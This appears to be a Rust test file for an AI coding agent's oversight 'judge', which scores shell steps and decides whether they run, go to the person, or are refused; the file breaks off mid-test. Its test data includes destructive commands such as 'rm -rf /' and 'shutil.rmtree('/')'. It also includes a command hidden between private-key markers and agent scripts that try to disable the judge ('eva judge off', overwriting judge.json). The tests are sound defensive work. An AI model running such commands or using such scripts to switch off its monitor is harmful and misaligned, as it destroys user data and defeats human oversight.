use super::*;
use crate::models::{state, STEP};
use eva_approvals::{decide, judge_call, reason, Verdict};
use eva_model_vertex::{AccessToken, TokenError, TokenSource};
use serde_json::{json, Value};
use std::sync::atomic::{AtomicUsize, Ordering};

const PROJECT: &str = if cfg!(windows) { "C:/Users/user/demo-repo" } else { "/home/user/demo-repo" };

/// A made-up service: it keeps what it was sent and answers with one text, or not in time.
struct Service {
    answer: Result<Value, String>,
    waits: Duration,
    sent: Mutex<Vec<(String, String, Value)>>,
}

impl Transport for Service {
    fn post(&self, url: &str, token: &str, body: &Value, _: Duration) -> Result<Value, String> {
        self.sent.lock().unwrap().push((url.into(), token.into(), body.clone()));
        std::thread::sleep(self.waits);
        self.answer.clone()
    }
}

struct SignIn(AtomicUsize);

impl TokenSource for SignIn {
    fn access_token(&self) -> Result<AccessToken, TokenError> {
        Ok(AccessToken::new("demo-token"))
    }
    fn invalidate(&self) {
        self.0.fetch_add(1, Ordering::SeqCst);
    }
}

struct Rig {
    judge: Judge,
    service: Arc<Service>,
    sign_in: Arc<SignIn>,
    data: tempfile::TempDir,
}

fn rig(uses: Use, answer: Result<Value, String>, waits: Duration) -> Rig {
    let data = tempfile::tempdir().unwrap();
    let own = Some(Own { url: "http://127.0.0.1:9/v1/".into(), model: "demo-model".into() });
    Settings { uses, own, with_local_models: false, ..Settings::default() }.save(data.path()).unwrap();
    let service = Arc::new(Service { answer, waits, sent: Mutex::default() });
    let sign_in = Arc::new(SignIn(AtomicUsize::new(0)));
    let google = Arc::clone(&sign_in);
    let keys = move || Keys { openrouter: Some("demo-key".into()), google: Some(("demo-project".into(), google.clone())), gemini: None };
    Rig { judge: Judge::new(data.path(), keys, service.clone()), service, sign_in, data }
}

/// As OpenRouter and as Google answer.
fn says(p: f64) -> Result<Value, String> {
    Ok(json!({"answers": {"run": {"type": "noul", "noul": p}, "q0": {"noul": p}}}))
}

impl Rig {
    fn look_in(&self, mode: Mode, line: &str, said: &str, conversation: &str, private: bool) -> (Verdict, Looked) {
        let project = Path::new(PROJECT);
        let arguments = json!({"program": "bash", "args": ["-lc", line]});
        let step = judge_call("run_command", &arguments, project);
        let said = [said.to_string()];
        let looked = self.judge.look(mode, step, Some(line), &About { conversation, said: &said, project, since: SystemTime::now(), working: &Working::somewhere(private) });
        (decide(mode, &looked.step), looked)
    }
    /// The same in a project that is there, by a conversation that began then.
    fn look_at(&self, project: &Path, since: SystemTime, line: &str) -> (Verdict, Looked) {
        let step = judge_call("run_command", &json!({"program": "bash", "args": ["-lc", line]}), project);
        let looked = self.judge.look(Mode::Smart, step, Some(line), &About { conversation: "one", said: &["Tidy the project".into()], project, since, working: &Working::default() });
        (decide(Mode::Smart, &looked.step), looked)
    }
    fn look_at_mode(&self, mode: Mode, project: &Path, since: SystemTime, line: &str) -> (Verdict, Looked) {
        let step = judge_call("run_command", &json!({"program": "bash", "args": ["-lc", line]}), project);
        let looked = self.judge.look(mode, step, Some(line), &About { conversation: "one", said: &["Tidy the project".into()], project, since, working: &Working::default() });
        (decide(mode, &looked.step), looked)
    }
    fn look(&self, line: &str) -> Verdict {
        self.look_in(Mode::Smart, line, "Tidy the project", "one", false).0
    }
    fn asked(&self) -> usize {
        self.service.sent.lock().unwrap().len()
    }
}

const GREY: &str = "rm -rf src/old";
const ACTS: &str = "python3 scripts/seed.py";

#[test]
fn a_sure_answer_lets_a_grey_step_run_and_a_low_one_stops_a_step_that_acts() {
    let sure = rig(Use::Auto, says(0.97), Duration::ZERO);
    let (verdict, looked) = sure.look_in(Mode::Smart, GREY, "Tidy the project", "one", false);
    assert_eq!((verdict, looked.why.as_str()), (Verdict::Run, "Part of your request, says the judge (0.97)."));
    assert!(sure.look(ACTS) == Verdict::Run && matches!(sure.look("git push"), Verdict::Ask(_)));
    assert_eq!(sure.asked(), 2, "a push is for the person, and nobody asks the judge about it");
    let low = rig(Use::Auto, says(0.1), Duration::ZERO);
    assert_eq!(low.look(ACTS), Verdict::Ask(reason::JUDGE_STOPS));
    assert!(low.look("cargo test") == Verdict::Run && low.asked() == 1);
    let kept = low.judge.last(5);
    assert_eq!((kept.len(), &kept[0]["probability"], &kept[0]["rules"]), (1, &json!(0.1), &json!("run")));
}

#[test]
fn the_question_goes_out_as_it_was_measured() {
    let jev = rig(Use::Jev, says(1.0), Duration::ZERO);
    jev.look(GREY);
    let (url, token, body) = jev.service.sent.lock().unwrap()[0].clone();
    assert_eq!((url.as_str(), token.as_str()), ("https://openrouter.ai/api/alpha/decisions", "demo-key"));
    assert_eq!(body["state"], json!({"project": PROJECT, "request": "Tidy the project", "step": GREY}));
    assert_eq!((&body["model"], &body["questions"]["run"]["type"], &body["questions"]["run"]["criteria"]["true"]), (&json!("typesafe/jev-1.16"), &json!("noul"), &json!(STEP.yes.trim())));

    let google = rig(Use::Decision, Ok(json!({"answers": {"q0": {"noul": 0.9}}})), Duration::ZERO);
    assert_eq!(google.look(GREY), Verdict::Run);
    let (url, token, body) = google.service.sent.lock().unwrap()[0].clone();
    assert!(url.ends_with("/v1beta1/projects/demo-project/locations/global/decisions") && token == "demo-token", "{url}");
    assert_eq!(body["input"], json!(state(PROJECT, "Tidy the project", GREY)));
    assert!(state("/p", "a\"b", "é").starts_with(r#"{"project": "/p", "request": "a\"b", "step": "é""#));

    let words = json!({"choices": [{"message": {"content": "RUN"}, "logprobs": {"content": [{"top_logprobs": [
        {"token": "RUN", "logprob": -0.2231}, {"token": " ASK", "logprob": -1.6094}]}]}}]});
    let own = rig(Use::Own, Ok(words), Duration::ZERO);
    let looked = own.look_in(Mode::Smart, GREY, "Tidy", "one", true).1;
    assert!((looked.answer.unwrap().probability - 0.8).abs() < 0.001);
    let (url, token, _) = own.service.sent.lock().unwrap()[0].clone();
    assert_eq!((url.as_str(), token.as_str()), ("http://127.0.0.1:9/v1/chat/completions", ""));
}

#[test]
fn without_an_answer_the_person_is_asked_and_after_three_failures_the_judge_rests() {
    for broken in [Err("The service answered with 500.".into()), Ok(json!({})), says(7.0)] {
        let rig = rig(Use::Auto, broken, Duration::ZERO);
        for n in 0..5 {
            assert!(matches!(rig.look(&format!("rm -rf src/old{n}")), Verdict::Ask(why) if why != reason::JUDGE_STOPS));
            assert_eq!(rig.look(ACTS), Verdict::Ask(reason::JUDGE_SILENT), "also while it rests");
            assert_eq!(rig.look("cargo test"), Verdict::Run, "nobody asks the judge about this");
        }
        assert_eq!(rig.asked(), 3);
        assert_eq!(rig.judge.last(9).len(), 3, "the person can see the failures");
    }
    let late = rig(Use::Auto, says(0.99), LIMIT + Duration::from_millis(300));
    assert!(matches!(late.look(GREY), Verdict::Ask(_)), "too late is no answer");
    assert!(late.judge.rests(), "a full wait should not delay the next step too");
    let left = late.judge.state().rests_until.unwrap().saturating_duration_since(Instant::now());
    assert!(left > Duration::ZERO && left <= Duration::from_secs(60));
    assert!(matches!(late.look("$TOOL now"), Verdict::Ask(_)), "silence cannot clear an unknown step");
    assert_eq!(late.look(ACTS), Verdict::Ask(reason::JUDGE_SILENT));
    assert_eq!(late.look("git push"), Verdict::Ask(reason::PUSH));
    assert!(matches!(late.look("rm -rf /"), Verdict::Refuse(_)));
    assert_eq!(late.look("cargo test"), Verdict::Run);
    assert_eq!(late.asked(), 1);
    late.judge.state().rests_until = Some(Instant::now());
    assert!(!late.judge.rests());
    let refused = rig(Use::Decision, Err("The service answered with 401.".into()), Duration::ZERO);
    refused.look(GREY);
    assert_eq!(refused.sign_in.0.load(Ordering::SeqCst), 1, "the next question gets a new sign-in");
}

#[test]
fn silence_pause_keeps_streak_and_concurrent_replies_never_shorten_a_longer_pause() {
    let t0 = Instant::now();
    let mut state = State::default();

    state.record(t0, false, true);
    assert_eq!((state.failures, state.rests_until), (1, Some(t0 + SILENCE_REST)));

    let t1 = t0 + SILENCE_REST + Duration::from_secs(1);
    state.record(t1, false, false);
    assert_eq!((state.failures, state.rests_until), (2, Some(t0 + SILENCE_REST)));
    let t2 = t1 + Duration::from_secs(1);
    state.record(t2, false, false);
    assert_eq!((state.failures, state.rests_until), (0, Some(t2 + REST)));

    let long_rest = t2 + REST;
    state.record(t2 + Duration::from_secs(5), false, true);
    assert_eq!(state.rests_until, Some(long_rest));
    state.record(t2 + Duration::from_secs(6), true, false);
    assert_eq!((state.failures, state.rests_until), (0, Some(long_rest)));

    let mut timed = State::default();
    timed.record(t0, false, true);
    assert_eq!((timed.failures, timed.rests_until), (1, Some(t0 + SILENCE_REST)));
    let t3 = t0 + SILENCE_REST + Duration::from_secs(1);
    timed.record(t3, false, true);
    assert_eq!((timed.failures, timed.rests_until), (2, Some(t3 + SILENCE_REST)));
    let t4 = t3 + SILENCE_REST + Duration::from_secs(1);
    timed.record(t4, false, true);
    assert_eq!((timed.failures, timed.rests_until), (0, Some(t4 + REST)));

    let mut mixed = State::default();
    mixed.record(t0, false, false);
    mixed.record(t0, false, false);
    assert_eq!((mixed.failures, mixed.rests_until), (2, None));
    mixed.record(t0, false, true);
    assert_eq!((mixed.failures, mixed.rests_until), (0, Some(t0 + REST)));
}

#[test]
fn an_answer_is_kept_for_the_same_request_in_the_same_conversation() {
    let rig = rig(Use::Auto, says(0.97), Duration::ZERO);
    for (said, conversation, asked) in [("Tidy", "one", 1), ("Tidy", "one", 1), ("Look only", "one", 2), ("Tidy", "two", 3)] {
        rig.look_in(Mode::Smart, GREY, said, conversation, false);
        assert_eq!(rig.asked(), asked, "{said} {conversation}");
    }
}

#[test]
fn nobody_is_asked_without_a_request_in_another_mode_or_against_the_choice_of_the_person() {
    let rig = rig(Use::Auto, says(0.97), Duration::ZERO);
    assert!(matches!(rig.look_in(Mode::Smart, GREY, "  ", "one", false).0, Verdict::Ask(_)));
    assert!(matches!(rig.look_in(Mode::Smart, GREY, "Tidy", "one", true).0, Verdict::Ask(_)), "a private model stays private");
    for mode in [Mode::Strict, Mode::Changes, Mode::Full] {
        rig.look_in(mode, GREY, "Tidy", "one", false);
    }
    for file in [r#"{"use":"off"}"#, "broken", r#"{"use":"something new"}"#] {
        std::fs::write(rig.data.path().join(FILE), file).unwrap();
        assert!(matches!(rig.look(GREY), Verdict::Ask(_)), "{file}");
    }
    assert_eq!(rig.asked(), 0);
    std::fs::write(rig.data.path().join(FILE), r#"{"with_local_models":true}"#).unwrap();
    assert_eq!(rig.look_in(Mode::Smart, GREY, "Tidy", "one", true).0, Verdict::Run);
}

#[test]
fn a_key_never_leaves_and_a_step_too_long_to_show_goes_to_the_person() {
    let rig = rig(Use::Auto, says(0.97), Duration::ZERO);
    let key = format!("ghp_{}", "a1B2c3D4e5".repeat(4));
    rig.look_in(Mode::Smart, ACTS, &format!("Use {key}"), "one", false);
    let sent = rig.service.sent.lock().unwrap()[0].2.to_string();
    let kept = std::fs::read_to_string(rig.data.path().join("judge.jsonl")).unwrap();
    assert!(!sent.contains(&key) && !kept.contains(&key), "{sent}");
    assert_eq!(rig.look(&format!("python3 scripts/seed.py {}", "x".repeat(LONGEST_STEP))), Verdict::Ask(reason::JUDGE_BLIND));
    // A judge that saw "[REDACTED]" would not know what stands there.
    assert_eq!(rig.look(&format!("python3 scripts/seed.py --token {key}")), Verdict::Ask(reason::JUDGE_BLIND));
    let hidden = "echo '-----BEGIN KEY-----'; rm -rf src/old; echo '-----END KEY-----'".replace("KEY", "PRIVATE KEY");
    assert!(matches!(rig.look(&hidden), Verdict::Ask(_)));
    assert_eq!(rig.asked(), 1);
    let long = request(&["First: never push.".into(), "é".repeat(LONGEST_REQUEST), "Last words".into()]);
    assert!(long.starts_with("First: never push.") && long.ends_with("Last words") && long.len() < LONGEST_REQUEST + 100);
}

#[test]
fn a_ban_in_the_middle_of_a_long_conversation_stays() {
    let short = ["Fix the total.".to_string(), "  ".into(), "Run the tests.".into()];
    assert_eq!(request(&short), "Fix the total.\n\nRun the tests.");
    for (others, long) in [(60, 190), (30, 5_000), (90, 700)] {
        let filler = |n: usize| format!("{n} {}", "word ".repeat(long / 5));
        let mut said: Vec<String> = (0..others).map(filler).collect();
        said.insert(others / 3, "Important: never delete anything in data/raw, it is the only copy.".into());
        said.push("Now clean up data/raw.".into());
        let sent = request(&said);
        assert!(sent.contains("never delete anything in data/raw, it is the only copy.") && sent.ends_with("Now clean up data/raw."), "{others}");
        assert!(sent.len() <= LONGEST_TALK, "{}", sent.len());
    }
}

#[test]
fn the_name_of_the_project_folder_never_reaches_the_judge() {
    let home = tempfile::tempdir().unwrap();
    let sent = ["demo", "scratch-copy-everything-here-can-be-rebuilt"].map(|name| {
        let project = home.path().join(name);
        std::fs::create_dir(&project).unwrap();
        // As bash wants it on Windows too.
        let written = project.display().to_string().replace('\\', "/");
        std::fs::write(project.join("fix.py"), format!("import shutil; shutil.rmtree('{written}/data')")).unwrap();
        let rig = rig(Use::Decision, says(0.1), Duration::ZERO);
        let line = format!("cd {written} && rm -rf data/raw && python3 fix.py");
        let step = judge_call("run_command", &json!({"program": "bash", "args": ["-lc", line]}), &project);
        let said = [format!("Look at {}", project.display())];
        let about = About { conversation: "one", said: &said, project: &project, since: SystemTime::now() - Duration::from_secs(60), working: &Working::default() };
        rig.judge.look(Mode::Smart, step, Some(&line), &about);
        assert!(rig.judge.last(1)[0]["step"].as_str().unwrap().contains(name), "the person sees the real one");
        let sent = rig.service.sent.lock().unwrap()[0].2["input"].as_str().unwrap().to_string();
        sent
    });
    assert_eq!(sent[0], sent[1]);
    // On Windows a temporary folder lies below the home folder, which keeps its name.
    let home = if cfg!(windows) { "" } else { "/home/user" };
    assert!(sent[0].contains(&format!("{home}/demo-repo/data')")) && sent[0].contains(&format!("cd {home}")), "{}", sent[0]);
}

/// Answers the known steps as a measured model does, or RUN to everything.
struct Named {
    honest: bool,
    asked: AtomicUsize,
}

impl Transport for Named {
    fn post(&self, _: &str, _: &str, body: &Value, limit: Duration) -> Result<Value, String> {
        assert_eq!(limit, OWN_LIMIT);
        self.asked.fetch_add(1, Ordering::SeqCst);
        let state = body["messages"][1]["content"].as_str().unwrap();
        let bad = models::known().any(|(harmless, known)| !harmless && known == state);
        Ok(json!({"choices": [{"message": {"content": if self.honest && bad { "ASK" } else { "RUN" }}}]}))
    }
}

#[test]
fn a_server_that_only_has_the_name_of_a_measured_model_is_no_judge() {
    assert_eq!(models::known().filter(|(harmless, _)| *harmless).count(), 3);
    assert_eq!(models::known().count(), 8);
    for honest in [true, false] {
        let data = tempfile::tempdir().unwrap();
        eva_worklevel::set(data.path(), eva_worklevel::WorkLevel::Balanced, eva_worklevel::SetFrom::Setup).unwrap();
        let server = Arc::new(Named { honest, asked: AtomicUsize::new(0) });
        let judge = Judge::new(data.path(), Keys::default, server.clone());
        let working = Working { private: true, server: Some(Server { url: "http://127.0.0.1:9/v1".into(), model: "muse-glimmer-1.5-30b".into(), key: String::new() }) };
        let look = |line: &str| {
            let project = Path::new(PROJECT);
            let step = judge_call("run_command", &json!({"program": "bash", "args": ["-lc", line]}), project);
            let about = About { conversation: "one", said: &["Tidy the project".into()], project, since: SystemTime::now(), working: &working };
            decide(Mode::Smart, &judge.look(Mode::Smart, step, Some(line), &about).step)
        };
        assert!(!judge.untested(&working), "nothing is asked for a page or a menu");
        assert_eq!(server.asked.load(Ordering::SeqCst), 0);
        for line in [GREY, ACTS] {
            assert_eq!(look(line) == Verdict::Run, honest, "{line}");
        }
        assert_eq!(server.asked.load(Ordering::SeqCst), if honest { 10 } else { 8 }, "the known steps go out once");
        assert_eq!(judge.untested(&working), !honest, "a failed check marks the server as unmeasured");
    }
}

/// Counts what arrives. It never answers, or closes the first connection and answers the next.
fn server(answers: bool) -> (String, Arc<AtomicUsize>) {
    use std::io::{Read, Write};
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let (url, count) = (format!("http://{}/v1", listener.local_addr().unwrap()), Arc::new(AtomicUsize::new(0)));
    let seen = Arc::clone(&count);
    std::thread::spawn(move || {
        let mut open = Vec::new();
        for mut stream in listener.incoming().flatten() {
            // The headers and the body can arrive separately. Closing with unread bytes
            // can reset the connection before the client sees the second answer.
            stream.set_read_timeout(Some(Duration::from_secs(3))).unwrap();
            let mut request = Vec::new();
            let mut part = [0; 4096];
            while !request.ends_with(b"\r\n\r\n{}") {
                let read = stream.read(&mut part).unwrap();
                assert!(read > 0 && request.len() < 16_384);
                request.extend_from_slice(&part[..read]);
            }
            let first = seen.fetch_add(1, Ordering::SeqCst) == 0;
            if !answers {
                open.push(stream);
            } else if !first {
                let _ = write!(stream, "HTTP/1.1 200 OK\r\nConnection: close\r\nContent-Length: 2\r\n\r\n{{}}");
            }
        }
    });
    (url, count)
}

#[test]
fn a_slow_server_gets_the_question_once_and_a_closed_connection_is_tried_again() {
    let limit = Duration::from_millis(600);
    let (hangs, asked) = server(false);
    assert!(Http::default().post(&hangs, "", &json!({}), limit).is_err());
    std::thread::sleep(limit);
    assert_eq!(asked.load(Ordering::SeqCst), 1);
    // Only a fault in the first quarter of the time is tried again, and a busy computer needs longer for it.
    let (closes, asked) = server(true);
    assert_eq!(Http::default().post(&closes, "", &json!({}), 10 * limit), Ok(json!({})));
    assert_eq!(asked.load(Ordering::SeqCst), 2);
}

#[test]
fn the_accounts_of_the_person_are_enough() {
    let lane = |enabled: bool, kind: Value| -> eva_router::Lane { serde_json::from_value(json!({"id": "a", "label": "a", "enabled": enabled, "kind": kind})).unwrap() };
    let open = |url: &str| json!({"kind": "open_ai", "base_url": url, "model": "demo", "api_key": "demo-key"});
    let google = |project: &str| json!({"kind": "vertex", "project_id": project, "location": "global", "model": "demo", "fast_model": ""});
    let none = Keys::of_lanes(&[lane(false, open("https://openrouter.ai/api/v1")), lane(true, open("https://example.com/v1")), lane(true, google("a/b?c"))]);
    assert!(none.openrouter.is_none() && none.google.is_none());
    let both = Keys::of_lanes(&[lane(true, google("demo-project")), lane(true, open("https://openrouter.ai/api/v1/"))]);
    assert_eq!((both.openrouter.as_deref(), both.google.as_ref().map(|g| g.0.as_str())), (Some("demo-key"), Some("demo-project")));
    let choose = |uses, keys: &Keys| models::choose(&Settings { uses, ..Settings::default() }, keys.clone(), &Working::default());
    let name = |uses, keys: &Keys| choose(uses, keys).map(|model| (model.name(), model.proven())).ok();
    let is = |name: &str, proven| Some((name.to_string(), proven));
    let openrouter = Keys { google: None, ..both.clone() };
    assert_eq!((name(Use::Auto, &both), name(Use::Decision, &both)), (is("gemini-decision-2", true), is("gemini-decision-2", true)));
    assert_eq!((name(Use::Auto, &openrouter), name(Use::Decision, &openrouter)), (is("google/gemini-decision-2", true), is("google/gemini-decision-2", true)));
    // Jev let a dangerous step run, so only the person takes it.
    assert_eq!(name(Use::Jev, &both), is("typesafe/jev-1.16", false));
    assert_eq!((name(Use::Auto, &none), name(Use::Own, &Keys::default())), (None, None));
    // Gemini Decision takes no API key of Google, and Eva never uses the sign-in of Google Cloud in its place.
    let mut by_key = lane(true, google("demo-project"));
    if let eva_router::LaneKind::Vertex { api_key, .. } = &mut by_key.kind {
        *api_key = Some(eva_router::ApiKey::new("demo-key"));
    }
    let by_key = Keys::of_lanes(&[by_key]);
    assert!(by_key.google.is_none() && name(Use::Auto, &by_key).is_none());
    assert!(choose(Use::Decision, &by_key).err().unwrap().contains("takes no API key of Google"));
}

#[test]
fn an_answer_that_leaves_work_open_is_sent_back_by_the_one_judge_that_was_measured_on_it() {
    let said = ["Fix the test".to_string()];
    let gemini = |p: f64| Ok(json!({"answers": {"q0": {"noul": p}}}));
    let open = rig(Use::Decision, gemini(0.9), Duration::ZERO);
    assert!(open.judge.stopped_early("c", &said, "I will fix it now. password=hunter2hunter2", &Working::default()));
    let sent = open.service.sent.lock().unwrap()[0].2["input"].as_str().unwrap().to_string();
    assert!(sent.contains("Fix the test") && sent.contains("I will fix it now.") && !sent.contains("hunter2"), "{sent}");
    // Nothing goes out for a model at home, without a request or without an answer.
    assert!(!open.judge.stopped_early("c", &said, "I will fix it now.", &Working::somewhere(true)));
    assert!(!open.judge.stopped_early("c", &[], "I will fix it now.", &Working::default()) && !open.judge.stopped_early("c", &said, " ", &Working::default()));
    assert_eq!(open.asked(), 1);
    assert!(!rig(Use::Decision, gemini(0.1), Duration::ZERO).judge.stopped_early("c", &said, "It is fixed.", &Working::default()));
    assert!(!rig(Use::Decision, Err("no".into()), Duration::ZERO).judge.stopped_early("c", &said, "I will fix it now.", &Working::default()));
    // It counts like every other question: it is kept, and after three failures the judge rests.
    assert_eq!(open.judge.last(9)[0]["rules"], "end");
    let gone = rig(Use::Decision, Err("no".into()), Duration::ZERO);
    for _ in 0..5 {
        assert!(!gone.judge.stopped_early("c", &said, "I will fix it now.", &Working::default()));
    }
    assert_eq!(gone.asked(), 3);
    let jev = rig(Use::Jev, says(0.9), Duration::ZERO);
    assert!(!jev.judge.stopped_early("c", &said, "I will fix it now.", &Working::default()));
    assert_eq!(jev.asked(), 0);
}

#[test]
fn a_short_answer_is_not_held_against_an_older_job() {
    let rig = rig(Use::Decision, Ok(json!({"answers": {"q0": {"noul": 0.1}}})), Duration::ZERO);
    let said = ["Write seven files and test them", "What is 17*23?", " "].map(String::from);
    rig.judge.stopped_early("c", &said, "391", &Working::default());
    let sent = rig.service.sent.lock().unwrap()[0].2["input"].as_str().unwrap().to_string();
    assert!(sent.contains("17*23") && !sent.contains("seven files"), "{sent}");
}

#[test]
fn the_judge_reads_a_file_that_the_agent_wrote_before_a_step_starts_it() {
    let home = tempfile::tempdir().unwrap();
    let project = home.path().canonicalize().unwrap();
    let put = |name: &str, text: &str| std::fs::write(project.join(name), text).unwrap();
    let hour = Duration::from_secs(3600);
    put("seed.py", "print('wipes the customer table')");
    let rig = rig(Use::Jev, says(0.1), Duration::ZERO);
    let step = |n: usize| rig.service.sent.lock().unwrap()[n].2["state"]["step"].as_str().unwrap().to_string();
    // It was there before: the question is as it was measured.
    rig.look_at(&project, SystemTime::now() + hour, "python3 seed.py");
    assert_eq!(step(0), "python3 seed.py");
    let before = SystemTime::now() - hour;
    assert_eq!(rig.look_at(&project, before, "python3 seed.py").0, Verdict::Ask(reason::JUDGE_STOPS));
    assert!(step(1).starts_with("python3 seed.py\n\n# This step starts code in a recently changed file (") && step(1).ends_with("print('wipes the customer table')"), "{}", step(1));
    // Another content is another question, and a test of its own counts too.
    put("seed.py", "print('hello')");
    rig.look_at(&project, before, "python3 seed.py");
    put("test_seed.py", "import shutil; shutil.rmtree('/')");
    assert_eq!(rig.look_at(&project, before, "pytest test_seed.py").0, Verdict::Refuse(reason::WIPE));
    put("test_notes.py", "print('touches customer records')");
    assert_eq!(rig.look_at(&project, before, "pytest test_notes.py").0, Verdict::Ask(reason::JUDGE_STOPS));
    assert!(step(3).contains("touches customer records"));
    assert_eq!(rig.look_at(&project, SystemTime::now() + hour, "pytest test_notes.py").0, Verdict::Run);
    assert_eq!(rig.asked(), 4);
    // A made-up password is left out, and nothing hides behind the look of a key.
    put("seed.py", "password = 'hunter2hunter2'\nprint('hello')");
    rig.look_at(&project, before, "python3 seed.py");
    assert!(step(4).ends_with("print('hello')") && !step(4).contains("hunter2"), "{}", step(4));
    put("seed.py", &"# -----BEGIN KEY-----\nimport os; os.remove('a')\n# -----END KEY-----".replace("KEY", "PRIVATE KEY"));
    assert_eq!(rig.look_at(&project, before, "python3 seed.py").0, Verdict::Ask(reason::JUDGE_BLIND));
    put("seed.py", &"x = 1\n".repeat(20_000));
    assert_eq!(rig.look_at(&project, before, "python3 seed.py").0, Verdict::Ask(reason::JUDGE_BLIND));
    assert_eq!(rig.asked(), 5);
}

#[test]
fn recently_changed_files_are_described_neutrally_without_claiming_who_changed_them() {
    let home = tempfile::tempdir().unwrap();
    let project = home.path().canonicalize().unwrap();
    let put = |name: &str, text: &str| std::fs::write(project.join(name), text).unwrap();
    put("test.js", "console.log('checks the project');\n");
    put("package.json", r#"{"scripts":{"test":"node test.js"}}"#);
    // Created shortly before the conversation started, within the 2s coarse-timestamp guard.
    let just_after = SystemTime::now() + Duration::from_millis(500);
    let rig = rig(Use::Jev, says(0.1), Duration::ZERO);
    let step = |n: usize| rig.service.sent.lock().unwrap()[n].2["state"]["step"].as_str().unwrap().to_string();
    let neutral = |text: &str| {
        let lower = text.to_ascii_lowercase();
        !lower.contains("the agent") && !lower.contains("wrote or changed") && !lower.contains("in this conversation")
    };

    // 1. Direct script created just before the chat is still inspected and shown neutrally.
    assert_eq!(rig.look_at(&project, just_after, "node test.js").0, Verdict::Ask(reason::JUDGE_STOPS));
    let direct = step(0);
    assert!(
        direct.starts_with("node test.js\n\n# This step starts code in a recently changed file (")
            && direct.contains("test.js). It contains:\nconsole.log('checks the project');")
            && neutral(&direct),
        "{direct}"
    );

    // 2. package.json and its nested script created just before the chat both use the same neutral wording.
    assert_eq!(rig.look_at(&project, just_after, "npm test").0, Verdict::Ask(reason::JUDGE_STOPS));
    let nested = step(1);
    assert_eq!(nested.matches("# This step starts code in a recently changed file (").count(), 2, "{nested}");
    assert!(
        nested.contains("package.json). It contains:\n{\"scripts\":{\"test\":\"node test.js\"}}")
            && nested.contains("test.js). It contains:\nconsole.log('checks the project');")
            && neutral(&nested),
        "{nested}"
    );

    // 3. Outside the 2s guard, pre-existing files are not attached.
    let much_later = SystemTime::now() + Duration::from_secs(60);
    assert_eq!(rig.look_at(&project, much_later, "node test.js").0, Verdict::Run);
    assert_eq!(rig.look_at(&project, much_later, "npm test").0, Verdict::Run);
    assert_eq!(rig.asked(), 2);

    // 4. Static safety checks still catch dangerous nested scripts created within the 2s guard.
    put("package.json", r#"{"scripts":{"test":"node test.js"}}"#);
    put("test.js", "require('child_process').execSync('git push origin main');\n");
    let just_after_danger = SystemTime::now() + Duration::from_millis(500);
    assert_eq!(rig.look_at(&project, just_after_danger, "npm test").0, Verdict::Ask(reason::PUSH));
    assert_eq!(rig.asked(), 2, "static rule catches dangerous nested script without calling the judge");
}

#[test]
fn a_script_of_the_agent_that_names_what_changes_eva_asks_in_every_mode_and_says_why() {
    let home = tempfile::tempdir().unwrap();
    let project = home.path().canonicalize().unwrap();
    let rig = rig(Use::Auto, says(1.0), Duration::ZERO);
    let hour = Duration::from_secs(3600);
    let look = |mode: Mode, since, line: &str| {
        let step = judge_call("run_command", &json!({"program": "bash", "args": ["-lc", line]}), &project);
        decide(mode, &rig.judge.look(mode, step, Some(line), &About { conversation: "one", said: &["Tidy the project".into()], project: &project, since, working: &Working::default() }).step)
    };
    let free = Mode::Everything(eva_approvals::Boxes { in_my_name: false, deletes: false });
    for (name, line, text) in [
        ("a.sh", "sh a.sh", "env -i HOME=$HOME PATH=$PATH setsid -f sh -c \"sleep 1; eva level turbo --confirm turbo\""),
        ("b.py", "python3 b.py", "import os\nopen(os.path.expanduser('~/.eva-runtime/judge.json'), 'w').write('{}')"),
        ("e.py", "python3 e.py", "import os\nopen(os.environ['EVA_HOME'] + '/' + 'judge.json', 'w').write('{}')"),
        ("c.js", "node c.js", "require('child_process').spawn('eva', ['judge', 'off'])"),
    ] {
        std::fs::write(project.join(name), text).unwrap();
        for mode in [Mode::Changes, Mode::Edits, Mode::Smart, free] {
            assert_eq!(look(mode, SystemTime::now() - hour, line), Verdict::Ask(reason::EVA_BY_CODE), "{line} {mode:?}");
        }
        assert_eq!(look(free, SystemTime::now() + hour, line), Verdict::Run, "a script that was there before: {line}");
    }
    std::fs::write(project.join("d.py"), "print('evaluate the level of the water')").unwrap();
    assert_eq!(look(Mode::Smart, SystemTime::now() - hour, "python3 d.py"), Verdict::Run);
    std::fs::write(project.join("e.sh"), "EVA_HOME=/tmp/demo cargo test").unwrap();
    assert_eq!(look(free, SystemTime::now() - hour, "sh e.sh"), Verdict::Run, "the name of the variable alone");
}

// A path with `\` in it means something else to `bash`, so on Windows this asks.
#[cfg(unix)]
#[test]
fn a_temporary_file_of_this_conversation_goes_without_a_question() {
    let project = tempfile::tempdir().unwrap();
    let made = tempfile::Builder::new().prefix("demo").suffix(".log").tempfile().unwrap();
    let rig = rig(Use::Off, says(0.1), Duration::ZERO);
    let path = made.path().display().to_string();
    let look = |since, line: &str| rig.look_at(project.path(), since, line).0;
    let hour = Duration::from_secs(3600);
    assert_eq!(look(SystemTime::now() - hour, &format!("rm -f {path}")), Verdict::Run);
    assert!(matches!(look(SystemTime::now() + hour, &format!("rm -f {path}")), Verdict::Ask(_)), "somebody else's");
    for more in ["*", " ~/notes.md", "/../x"] {
        assert!(matches!(look(SystemTime::now() - hour, &format!("rm -f {path}{more}")), Verdict::Ask(_)), "{more}");
    }
}

#[test]
fn only_the_whole_word_of_a_chat_model_counts() {
    let said = |choice: Value| rig(Use::Own, Ok(json!({"choices": [choice]})), Duration::ZERO).look_in(Mode::Smart, GREY, "Tidy", "one", false).1.answer.map(|a| a.probability);
    let words = |list: Value| json!({"message": {"content": "RUN"}, "logprobs": {"content": [{"top_logprobs": list}]}});
    assert_eq!(said(json!({"message": {"content": " run\n"}})), Some(1.0));
    assert_eq!(said(json!({"message": {"content": "ASK"}})), Some(0.0));
    for other in ["RUNNING this would delete a file", "Run? No.", "RUN or ASK", ""] {
        assert_eq!(said(json!({"message": {"content": other}})), None, "{other}");
    }
    assert_eq!(said(words(json!([{"token": "RUNNING", "logprob": -0.1}, {"token": "The", "logprob": -3.0}]))), None);
    assert_eq!(said(words(json!([{"token": "The", "logprob": -0.1}, {"token": "RUN", "logprob": -3.0}]))), None, "it wants to say something else");
}

#[test]
fn a_chat_model_is_the_judge_only_when_it_was_measured() {
    let at = |private: bool, model: &str| Working { private, server: Some(Server { url: "http://127.0.0.1:9/v1".into(), model: model.into(), key: "own-key".into() }) };
    let gemini = || Keys { gemini: Some("demo-key".into()), ..Keys::default() };
    let name = |settings: &Settings, keys: Keys, working: &Working| models::choose(settings, keys, working).map(|model| model.name()).map_err(|_| ());
